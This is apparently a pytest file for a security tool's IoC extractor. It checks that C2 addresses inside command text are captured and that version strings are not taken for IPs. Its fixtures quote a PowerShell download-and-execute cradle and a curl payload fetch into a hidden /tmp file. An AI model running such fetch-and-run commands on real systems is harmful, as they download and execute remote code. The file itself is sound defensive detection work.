"""IoC extraction must pull C2 IPs/URLs embedded in command/message/script text.

Regression: a C2 address written inside a PowerShell download cradle
(`IEX (...).DownloadString('http://10.50.1.99/x')`) or an exfil POST body lives
only in the command text, not in a structured source.ip/url field — so the
extractor captured the command line but never the actual network IoC.
"""

from src.storage.models import IoCType
from src.storage.smart_extractor import SmartExtractor


def _vals(iocs, ioc_type):
    return {i.value for i in iocs if i.type == ioc_type}


def test_c2_ip_and_url_extracted_from_message_cradle():
    ex = SmartExtractor()
    event = {"message": "IEX (New-Object Net.WebClient).DownloadString('http://10.50.1.99/cs-range')"}
    iocs = ex.extract_iocs_from_elasticsearch({"events": [event]})
    assert "10.50.1.99" in _vals(iocs, IoCType.IP)
    assert any("10.50.1.99" in u for u in _vals(iocs, IoCType.URL))


def test_ip_extracted_from_process_command_line():
    ex = SmartExtractor()
    event = {"process": {"command_line": "curl -s -o /tmp/.cache.bin https://203.0.113.5/payload"}}
    iocs = ex.extract_iocs_from_elasticsearch({"events": [event]})
    assert "203.0.113.5" in _vals(iocs, IoCType.IP)


def test_powershell_version_string_not_mistaken_for_ip():
    ex = SmartExtractor()
    event = {"message": "HostVersion=5.1.20348.4294 EngineVersion=5.1.20348.4294"}
    iocs = ex.extract_iocs_from_elasticsearch({"events": [event]})
    assert _vals(iocs, IoCType.IP) == set(), "version string must not be extracted as an IP"


def test_embedded_ip_deduped_with_structured_field():
    ex = SmartExtractor()
    event = {
        "source": {"ip": "10.50.1.99"},
        "message": "connect back to 10.50.1.99",
    }
    iocs = ex.extract_iocs_from_elasticsearch({"events": [event]})
    ips = [i for i in iocs if i.type == IoCType.IP and i.value == "10.50.1.99"]
    assert len(ips) == 1, "the same IP in a field and in text must dedupe to one IoC"
